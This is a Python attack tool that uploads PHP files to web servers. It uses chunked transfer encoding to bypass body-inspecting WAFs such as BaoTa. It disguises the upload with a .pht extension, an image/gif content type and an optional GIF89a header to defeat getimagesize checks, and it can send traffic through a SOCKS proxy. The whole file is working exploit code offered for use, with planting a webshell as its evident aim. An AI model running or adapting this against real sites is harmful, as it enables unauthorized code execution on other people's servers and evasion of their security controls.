#!/usr/bin/env python3
"""Chunked-multipart uploader that bypasses body-inspecting WAFs (宝塔 etc.).

Usage:
  python3 chunked_upload.py --ip 1.2.3.4 --host target.com --path /api/common/upload \
      --filename x.pht --payload '<?php echo md5(1); ?>' [--socks 127.0.0.1:9075]

The request is sent with Transfer-Encoding: chunked so the WAF does not parse
multipart bodies, while PHP-FPM still fills $_FILES. Requires the curl binary.
"""
import argparse
import subprocess
import time
import uuid


def build_body(fields, filename, content, ctype, boundary):
    out = b''
    for k, v in fields.items():
        out += (f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n').encode()
    out += (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; '
            f'filename="{filename}"\r\nContent-Type: {ctype}\r\n\r\n').encode()
    out += content + b'\r\n'
    out += f'--{boundary}--\r\n'.encode()
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--ip', required=True)
    ap.add_argument('--host', required=True)
    ap.add_argument('--path', default='/api/common/upload')
    ap.add_argument('--filename', default='x.pht')
    ap.add_argument('--payload', default='<?php echo "PWN_".md5(1); ?>')
    ap.add_argument('--ctype', default='image/gif', help='image/gif makes a GIF89a header optional')
    ap.add_argument('--gif', action='store_true', help='prepend GIF89a header to pass getimagesize')
    ap.add_argument('--socks', default='', help='e.g. 127.0.0.1:9075')
    ap.add_argument('--field', default='file')
    a = ap.parse_args()

    content = a.payload.encode()
    if a.gif:
        content = b'GIF89a\x01\x00\x01\x00\x00\x00\x00;' + content
    boundary = '----W' + uuid.uuid4().hex
    body = build_body({}, a.filename, content, a.ctype, boundary)
    if a.field != 'file':
        body = body.replace(b'name="file"', f'name="{a.field}"'.encode())

    cmd = ['curl', '-sSk', '-m', '30']
    if a.socks:
        cmd += ['--socks5-hostname', a.socks]
    cmd += ['-H', f'Host: {a.host}',
            '-H', f'Content-Type: multipart/form-data; boundary={boundary}',
            '-H', 'Transfer-Encoding: chunked',
            '--data-binary', '@-', '-o', '-', '-w', '\n[%{http_code}]',
            f'https://{a.ip}{a.path}']
    t = time.time()
    p = subprocess.run(cmd, input=body, capture_output=True, timeout=45)
    print(p.stdout.decode('utf-8', 'ignore')[:600])
    print(f'elapsed={time.time() - t:.2f}s')


if __name__ == '__main__':
    main()
